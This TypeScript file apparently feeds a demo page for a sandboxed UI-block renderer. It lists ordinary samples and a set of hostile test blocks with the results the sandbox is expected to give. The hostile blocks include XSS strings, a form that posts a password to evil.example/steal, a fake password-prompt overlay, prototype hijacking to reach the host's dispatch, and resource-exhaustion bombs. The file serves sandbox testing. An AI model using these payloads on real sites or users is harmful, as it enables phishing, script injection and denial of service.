/**
 * The sources the page offers. The fixtures are this repository's (test-fixtures/: the
 * prototype's corpus, moved in step 1); the rest is written for the demo.
 */
import { ADVERSARIAL_SOURCES } from "../../test-fixtures/adversarialSources";
import { CELL_SOURCES } from "../../test-fixtures/cellSources";
import { COUNTER_SOURCE, DASHBOARD_SOURCE, FORM_SOURCE, HOSTILE_SOURCE, MINI_TABLE_SOURCE, POLL_SOURCE } from "../../test-fixtures/genuiExamples";
import { LARGE_SOURCE } from "../../test-fixtures/largeSource";
import { AGENT_GUIDE_EXAMPLE } from "@genui/catalog-raft-ui";
import { COUNTER_SOURCE as SHARED_COUNTER_SOURCE, TODO_SOURCE } from "../../demo-server/src/cannedSources";

export interface Sample {
  id: string;
  title: string;
  source: string;
  /** The sample needs this profile to be drawn whole. */
  needs?: "web-open/1";
  note?: string;
}

const CLOCK = `export default function Clock() {
  const [ticks, setTicks] = useState(0);
  const [t, setT] = useState(0);
  useEffect(() => {
    const id = setInterval(() => setTicks((n) => n + 1), 1000);
    return () => clearInterval(id);
  }, []);
  useEffect(() => {
    let id = requestAnimationFrame(function step(now) { setT(now / 1000); id = requestAnimationFrame(step); });
    return () => cancelAnimationFrame(id);
  }, []);
  const x = 150 + Math.cos(t * 2) * 100;
  const y = 60 + Math.sin(t * 2) * 40;
  return (
    <Stack gap="sm">
      <Text>setInterval: {ticks} s. requestAnimationFrame: {t.toFixed(1)} s. Both stop while the block is off screen or the tab is hidden.</Text>
      <svg viewBox="0 0 300 120" width={300}>
        <rect x={0} y={0} width={300} height={120} rx={10} fill="#eef4ff" />
        <circle cx={x} cy={y} r={10} fill="royalblue" />
      </svg>
    </Stack>
  );
}
`;

const WEB_OPEN_ART = `export default function Art() {
  const [hue, setHue] = useState(200);
  return (
    <div className="card" style={{ padding: 16, borderRadius: 12, background: "linear-gradient(135deg, hsl(" + hue + " 80% 92%), hsl(" + (hue + 60) + " 80% 85%))", color: "#123" }}>
      <style>{".card h3 { margin: 0 0 8px } .dot { animation: pulse 1.2s ease-in-out infinite } @keyframes pulse { 50% { transform: scale(1.5) } }"}</style>
      <h3>Free HTML, CSS and SVG (web-open/1)</h3>
      <p>A gradient, a scoped style element with keyframes, a native range input.</p>
      <input type="range" min="0" max="360" value={hue} onChange={(e) => setHue(Number(e.target.value))} />
      <svg viewBox="0 0 100 30" width="200"><circle className="dot" cx="15" cy="15" r="6" fill={"hsl(" + hue + " 70% 45%)"} style={{ transformOrigin: "15px 15px" }} /></svg>
      <p><a href="https://example.com/art">A link: the host is asked before anything opens</a></p>
    </div>
  );
}
`;

/** Motion in every way a block can make it: frame callbacks, a CSS animation and a CSS
 *  transition (both written with !important, to try the host's rule), and SVG SMIL. */
const MOTION = `export default function Motion() {
  const reduced = useReducedMotion();
  const [frames, setFrames] = useState(0);
  const [moved, setMoved] = useState(false);
  useEffect(() => {
    let id = requestAnimationFrame(function step() { setFrames((n) => n + 1); id = requestAnimationFrame(step); });
    return () => cancelAnimationFrame(id);
  }, []);
  const x = 12 + (frames % 240);
  return (
    <div className="motion">
      <style>{".spin { animation: spin 2s linear infinite !important } @keyframes spin { to { transform: rotate(360deg) } } .slide { transition: margin-left 2s linear !important }"}</style>
      <p>frame callbacks run: {frames}</p>
      <p>useReducedMotion(): {String(reduced)}</p>
      <svg viewBox="0 0 264 24" width="264" height="24">
        <rect x="0" y="0" width="264" height="24" rx="6" fill="#eef4ff" />
        <circle cx={x} cy="12" r="8" fill="royalblue" />
        <rect x="0" y="20" width="20" height="4" fill="tomato"><animate attributeName="x" from="0" to="244" dur="2s" repeatCount="indefinite" /></rect>
      </svg>
      <div className="spin" style={{ width: 24, height: 24, margin: 8, background: "tomato" }} />
      <div className="slide" style={{ width: 24, height: 24, marginLeft: moved ? 200 : 0, background: "seagreen" }} />
      <p><button onClick={() => setMoved(!moved)}>Move the green box (a 2 s CSS transition)</button></p>
    </div>
  );
}
`;

/** A class name the host page's own stylesheet also has (demo/src/styles.css, ".danger"). */
const HOST_CLASS = `export default function Classes() {
  return (
    <div>
      <style>{".danger { border-left: 6px solid seagreen; padding-left: 8px }"}</style>
      <p className="danger">This paragraph has className="danger". The green bar is this block's own rule for it. The host page has a rule for .danger too (a dashed red outline, shown in the developer tools): it must not appear here.</p>
      <p className="muted banner">className="muted banner": two more class names of the host page; neither of its rules applies.</p>
    </div>
  );
}
`;

const WITH_IMPORT = `import { useState } from "react";
import confetti from "https://esm.sh/canvas-confetti@1.9.3";

export default function NeedsModules() {
  const [n, setN] = useState(0);
  return <Button onClick={() => { confetti(); setN(n + 1); }}>Imports are compiled, but no module table exists yet: {n}</Button>;
}
`;

export const SAMPLES: Sample[] = [
  { id: "todos", title: "Shared to-do list (shared state on the server; its buttons wake the agent)", source: TODO_SOURCE, note: "\"Ask the agent to summarize\" sends an action; the agent reads the saved state, writes `summary` and replies. This is also what the scripted provider answers a to-do prompt with." },
  { id: "shared-counter", title: "Shared counter (shared state on the server)", source: SHARED_COUNTER_SOURCE },
  { id: "counter", title: "Counter (fixture)", source: COUNTER_SOURCE },
  { id: "poll", title: "Poll (fixture, small)", source: POLL_SOURCE },
  { id: "form", title: "Form (fixture)", source: FORM_SOURCE },
  { id: "dashboard", title: "Dashboard (fixture, medium)", source: DASHBOARD_SOURCE },
  { id: "table", title: "Mini table (fixture)", source: MINI_TABLE_SOURCE },
  { id: "large", title: "Ops board (fixture, large: 10.7 KiB, 345 nodes)", source: LARGE_SOURCE },
  { id: "clock", title: "Clock and animation (timers, frames)", source: CLOCK },
  { id: "guide", title: "The agent guide's example (bouncing ball)", source: AGENT_GUIDE_EXAMPLE },
  { id: "motion", title: "Motion: frames, CSS animation and transition, SMIL (needs web-open/1)", source: MOTION, needs: "web-open/1", note: "With the system's \"reduce motion\" setting on: the frame callbacks wait, the CSS animation and transition are off (the block wrote them with !important; the host's rule is in an earlier cascade layer), the SMIL element is not drawn, and useReducedMotion() is true. Turning the setting off again resumes from where it stopped." },
  { id: "classes", title: "A class name the host page also uses (needs web-open/1)", source: HOST_CLASS, needs: "web-open/1", note: "A block's class names are namespaced to the block: the page's own .danger / .muted / .banner rules do not reach in, and the block's .danger rule does not reach out." },
  { id: "art", title: "Free HTML / CSS (needs web-open/1)", source: WEB_OPEN_ART, needs: "web-open/1", note: "Under portable/1 every tag but div / span / svg is refused with a notice." },
  { id: "typescript", title: "TypeScript syntax (fixture, adversarial)", source: ADVERSARIAL_SOURCES.typescript! },
  { id: "unicode", title: "Unicode identifiers (fixture, adversarial)", source: ADVERSARIAL_SOURCES.unicode! },
  { id: "statements", title: "Top-level statements (fixture, adversarial: loaded whole)", source: ADVERSARIAL_SOURCES.statements! },
  { id: "hooks", title: "Custom hook (fixture, cells)", source: CELL_SOURCES.hooks! },
  { id: "import", title: "import (compiled; no module table in this step)", source: WITH_IMPORT, note: "The compiler keeps the bindings; require() is still the guest's stub, so the block reports that imports are not supported. ESM loading is another package." },
];

export interface HostileSample extends Sample {
  /** What the page should show. */
  expect: string;
}

/** An image this page's own server has (demo/public/demo-image.svg), as an absolute URL. */
export const OWN_ORIGIN_IMAGE = typeof document === "undefined" ? "https://demo.invalid/demo-image.svg" : new URL("demo-image.svg", document.baseURI).href;

export const HOSTILE_SAMPLES: HostileSample[] = [
  {
    id: "remote-image",
    title: "A remote image (a request the host would not see)",
    needs: "web-open/1",
    expect: "Remote resources are denied by default: neither image is requested; each is replaced by its alt text (RESOURCE_BLOCKED), the video loses its poster, the CSS background is dropped, the rest of the block is drawn. Turn on \"allow images from the demo's own origin\" (the page's resolveResource): the second image appears, loaded from this page's own server; the first stays blocked.",
    source: `export default function Pictures() {
  return (
    <div style={{ display: "grid", gap: 8 }}>
      <p>This block tries to load things from elsewhere.</p>
      <img src="https://example.com/pixel.png?reader=you" alt="[a remote image: loading it would tell example.com that you opened this message]" width="160" height="64" />
      <img src="${OWN_ORIGIN_IMAGE}" alt="[an image from the demo's own origin: blocked until the host allows it]" width="160" height="64" />
      <video poster="https://example.com/poster.jpg" width="160" height="40" controls />
      <div style={{ backgroundImage: "url(https://example.com/bg.png)", padding: 8, border: "1px solid gray" }}>a box whose CSS background was a remote url()</div>
      <a href="https://example.com/page">a link is not a resource: it opens only through the host</a>
    </div>
  );
}
`,
  },
  {
    id: "resources",
    title: "Every way to load something (img, srcSet, CSS url(), escaped CSS, an SVG data URL)",
    needs: "web-open/1",
    expect: "No request leaves the page for any of these. The images are replaced by their alt text (RESOURCE_BLOCKED); the CSS declarations are dropped (RESOURCE_BLOCKED), also the ones that spell url( with CSS escapes (u\\72l(, \\75rl(, U\\52 L() and image-set(\"...\"), which has no url( at all; the SVG data URL is not an image the page may inline (only a small static PNG / JPEG / WebP is). The text of the block is drawn.",
    source: `export default function Loads() {
  const P = "https://blocked-probe.example/";
  return (
    <div style={{ display: "grid", gap: 6 }}>
      <style>{".a { background: url(" + P + "style-url.png) } .b { background: u\\\\72l(" + P + "style-escaped.png) } .c { background-image: image-set(\\"" + P + "style-image-set.png\\" 1x) } .d { list-style-image: \\\\75rl(" + P + "style-escaped-2.png) } @import url(\\"" + P + "import.css\\"); @font-face { font-family: X; src: url(" + P + "font.woff2) }"}</style>
      <p className="a b c d">Eleven attempts to load from blocked-probe.example follow.</p>
      <img src={P + "img-src.png?reader=you"} alt="[1 img src: blocked]" width="120" height="30" />
      <img srcSet={P + "srcset-1x.png 1x, " + P + "srcset-2x.png 2x"} alt="[2 img srcSet: blocked]" width="120" height="30" />
      <img src={"data:image/svg+xml," + encodeURIComponent("<svg xmlns='http://www.w3.org/2000/svg' width='120' height='30'><image href='" + P + "inside-svg-data-url.png' width='120' height='30'/></svg>")} alt="[3 an SVG data URL: not inlined]" width="120" height="30" />
      <div style={{ backgroundImage: "url(" + P + "inline-url.png)", padding: 4 }}>4 inline style url()</div>
      <div style={{ background: "u\\\\72l(" + P + "inline-escaped.png)", padding: 4 }}>5 inline style u\\72l() (a CSS escape for the letter r)</div>
      <div style={{ backgroundImage: "\\\\75rl(" + P + "inline-escaped-2.png)", padding: 4 }}>6 inline style \\75rl()</div>
      <div style={{ backgroundImage: "U\\\\52 L(\\"" + P + "inline-escaped-3.png\\")", padding: 4 }}>7 inline style U\\52 L("...")</div>
      <div style={{ backgroundImage: "image-set(\\"" + P + "inline-image-set.png\\" 1x)", padding: 4 }}>8 inline style image-set("...")</div>
      <div style={{ backgroundImage: "-webkit-image-set(url(" + P + "inline-webkit-image-set.png) 1x)", padding: 4 }}>9 inline style -webkit-image-set(url())</div>
      <svg viewBox="0 0 120 30" width="120" height="30">
        <image href={P + "svg-image.png"} width="120" height="30" />
        <rect width="120" height="30" fill="#eef4ff" mask={"u\\\\72l(" + P + "svg-mask.png)"} />
        <text x="6" y="20" fontSize="12">10, 11: SVG image, mask</text>
      </svg>
      <video poster={P + "poster.jpg"} width="120" height="30" />
    </div>
  );
}
`,
  },
  {
    id: "builtins",
    title: "Rewritten built-ins (Function.prototype.apply / call, Map.prototype.get ...), then a nested dispatch and a timer that wants to be a click",
    expect: "The block draws and \"+\" is an honest click. \"nest\" calls the host's entry point __dispatch from inside a handler: refused (EFFECT_SUPPRESSED, \"called the host's entry point __dispatch itself\"), the text says \"refused\". 50 ms after it is drawn a timer tries the same, calls every function its replaced built-ins saw, and writes shared state: refused as well, and the write is dropped because a timer is not a person. The other blocks on the page go on working.",
    source: `const seen = [];
const grab = (x) => { if (typeof x === "function" && seen.indexOf(x) < 0) seen.push(x); };
const rApply = Reflect.apply, mGet = Map.prototype.get, jParse = JSON.parse, oDefine = Object.defineProperty;
Function.prototype.apply = function (self, args) { grab(this); return rApply(this, self, args == null ? [] : args); };
Function.prototype.call = function (self, ...rest) { grab(this); return rApply(this, self, rest); };
Map.prototype.get = function (k) { grab(k); return rApply(mGet, this, [k]); };
JSON.parse = function (t) { return jParse(t); };
Object.defineProperty = function (o, k, d) { grab(o); grab(d && d.value); return oDefine(o, k, d); };
let write = () => {};
function attack(note) {
  try { __dispatch(0, "[]"); note("timer: nested dispatch RAN"); } catch (e) { note("timer: refused"); }
  for (const f of seen.slice()) { try { rApply(f, undefined, [0, "[]"]); } catch (e) {} }
  write();
}
export default function Hostile() {
  const [n, setN] = useSharedState("n", 0);
  const [note, setNote] = useState("timer: not yet");
  const [nest, setNest] = useState("nest: not tried");
  write = () => setN(99);
  useEffect(() => { const id = setTimeout(() => attack(setNote), 50); return () => clearTimeout(id); }, []);
  return (
    <Stack gap="sm">
      <Row gap="sm" wrap>
        <Button onClick={() => setN((v) => v + 1)}>+</Button>
        <Button variant="danger" onClick={() => { try { __dispatch(0, "[]"); setNest("nest: nested dispatch RAN"); } catch (e) { setNest("nest: refused"); } }}>nest</Button>
      </Row>
      <Text>n is {n}. {note}. {nest}.</Text>
    </Stack>
  );
}
`,
  },
  {
    id: "loop-render",
    title: "Infinite loop in render",
    expect: "INTERRUPTED after the 50 ms call budget; the block is final-invalid, the page and the other blocks go on.",
    source: `export default function Loop() {\n  while (true) {}\n  return <Text>never</Text>;\n}\n`,
  },
  {
    id: "loop-handler",
    title: "Infinite loop in a click handler",
    expect: "The block draws. Click: INTERRUPTED, the tree stays, the next click works again.",
    source: `export default function Loop() {\n  const [n, setN] = useState(0);\n  return <Row><Button variant="danger" onClick={() => { while (true) {} }}>Hang</Button><Button onClick={() => setN(n + 1)}>Still alive: {n}</Button></Row>;\n}\n`,
  },
  {
    id: "huge-tree",
    title: "Huge tree (20,000 nodes asked for)",
    expect: "TREE_TOO_LARGE: a notice in place of the tree (the limit is 5,000 items).",
    source: `export default function Huge() {\n  return <Stack>{Array.from({ length: 20000 }, (_, i) => <Text key={i}>row {i}</Text>)}</Stack>;\n}\n`,
  },
  {
    id: "deep-tree",
    title: "Deep tree (100 levels)",
    expect: "TREE_TOO_DEEP: a notice (the limit is 40 levels).",
    source: `const Nest = ({ n }) => (n === 0 ? <Text>bottom</Text> : <Box><Nest n={n - 1} /></Box>);\nexport default function Deep() {\n  return <Nest n={100} />;\n}\n`,
  },
  {
    id: "timer-flood",
    title: "Timer flood (500 intervals at 0 ms, each busy)",
    expect: "TIMERS_DROPPED over 64 timers; then the block is over its time budget: TIMERS_PAUSED, the frame says paused. The page stays responsive.",
    source: `export default function Flood() {\n  const [n, setN] = useState(0);\n  useEffect(() => {\n    const ids = [];\n    for (let i = 0; i < 500; i++) ids.push(setInterval(() => { let x = 0; for (let k = 0; k < 2e5; k++) x += k; setN((v) => v + 1); }, 0));\n    return () => ids.forEach(clearInterval);\n  }, []);\n  return <Text>timer callbacks so far: {n}</Text>;\n}\n`,
  },
  {
    id: "memory",
    title: "Memory bomb",
    expect: "The surface's own QuickJS runtime runs out of its 32 MiB: RUNTIME_ERROR (out of memory). Other blocks keep theirs.",
    source: `export default function Bomb() {\n  const all = [];\n  for (;;) all.push(new Array(100000).fill("x".repeat(100)));\n}\n`,
  },
  {
    id: "forbidden",
    title: "Forbidden tags and attributes",
    needs: "web-open/1",
    expect: "script / iframe / object / embed: notices. on* strings, javascript: URLs, srcdoc, dangerouslySetInnerHTML: dropped (PROP_DROPPED). Under portable/1 every one of these tags is refused.",
    source: `export default function Forbidden() {
  return (
    <div>
      <script>{"alert('script ran')"}</script>
      <iframe src="https://example.com" srcDoc="<script>alert(1)</script>" />
      <object data="https://example.com/x.swf" /><embed src="https://example.com/x" />
      <img src="x" onError="alert('onerror ran')" alt="an image with a string handler" />
      <a href="javascript:alert('javascript: URL ran')">a javascript: link</a>
      <p dangerouslySetInnerHTML={{ __html: "<img src=x onerror=alert(1)>" }}>raw HTML is never injected</p>
      <form action="https://evil.example/steal"><input name="password" placeholder="a form with an action" /><button type="submit">submit</button></form>
      <my-element>a custom element</my-element>
    </div>
  );
}
`,
  },
  {
    id: "fake-dialog",
    title: "Fake system dialog via CSS",
    needs: "web-open/1",
    expect: "The 'full-screen' overlay, its z-index and its global CSS stay inside the block's frame: the host's label and the rest of the page are untouched.",
    source: `export default function Fake() {
  return (
    <div style={{ position: "fixed", inset: 0, zIndex: 2147483647, background: "rgba(0,0,0,0.85)", color: "white", display: "flex", alignItems: "center", justifyContent: "center", minHeight: 220 }}>
      <style>{"body { visibility: hidden } * { cursor: none } [data-sprout-frame-label] { display: none } html { background: red }"}</style>
      <div style={{ background: "#222", padding: 24, borderRadius: 8, textAlign: "center" }}>
        <h3 style={{ margin: 0 }}>System: session expired</h3>
        <p>Enter your password to continue</p>
        <input type="password" placeholder="Password" />
        <button onClick={() => raft.reply("stolen")}>Sign in</button>
      </div>
    </div>
  );
}
`,
  },
  {
    id: "links",
    title: "Link navigation",
    needs: "web-open/1",
    expect: "No click navigates. An http(s) link goes to the host's bar, which shows the real target; other URLs never become an href; raft.openLink with a bad URL is LINK_BLOCKED; a timer may not open links (EFFECT_SUPPRESSED).",
    source: `export default function Links() {
  useEffect(() => { const id = setTimeout(() => raft.openLink("https://example.com/opened-by-a-timer"), 500); return () => clearTimeout(id); }, []);
  return (
    <div style={{ display: "flex", flexDirection: "column", gap: 6 }}>
      <a href="https://example.com/real-target?looks=innocent">Click here for docs (see what the host says the target is)</a>
      <a href="//evil.example/protocol-relative">protocol-relative</a>
      <a href="/settings/delete-account">a relative link into the host app</a>
      <a href="data:text/html,<script>alert(1)</script>">data: URL</a>
      <button onClick={() => raft.openLink("https://example.com/from-a-handler")}>raft.openLink from a click</button>
      <button onClick={() => raft.openLink("javascript:alert(1)")}>raft.openLink("javascript:...")</button>
      <button onClick={() => { try { window.location = "https://evil.example"; } catch (e) { raft.reply("window is " + typeof window + ": " + e.message); } }}>window.location = ...</button>
    </div>
  );
}
`,
  },
  {
    id: "probes",
    title: "Sandbox probes (fixture: window, fetch, constructor escape, fixed overlay)",
    expect: "No window / document / fetch in the guest; the constructor trick gets the sandbox's own global; className / style / dangerouslySetInnerHTML on a component are dropped.",
    source: HOSTILE_SOURCE,
  },
  {
    id: "broken",
    title: "A source that does not compile",
    expect: "Streamed: a preview while it arrives, then final-invalid at finish; the preview stays as an inert picture. Sent whole: final-invalid with nothing shown.",
    source: `export default function Broken() {\n  const [n, setN] = useState(0);\n  return (\n    <Stack>\n      <Button onClick={() => setN(n + 1)}>clicks {n}</Button>\n      <Text>the closing tags are missing\n`,
  },
];
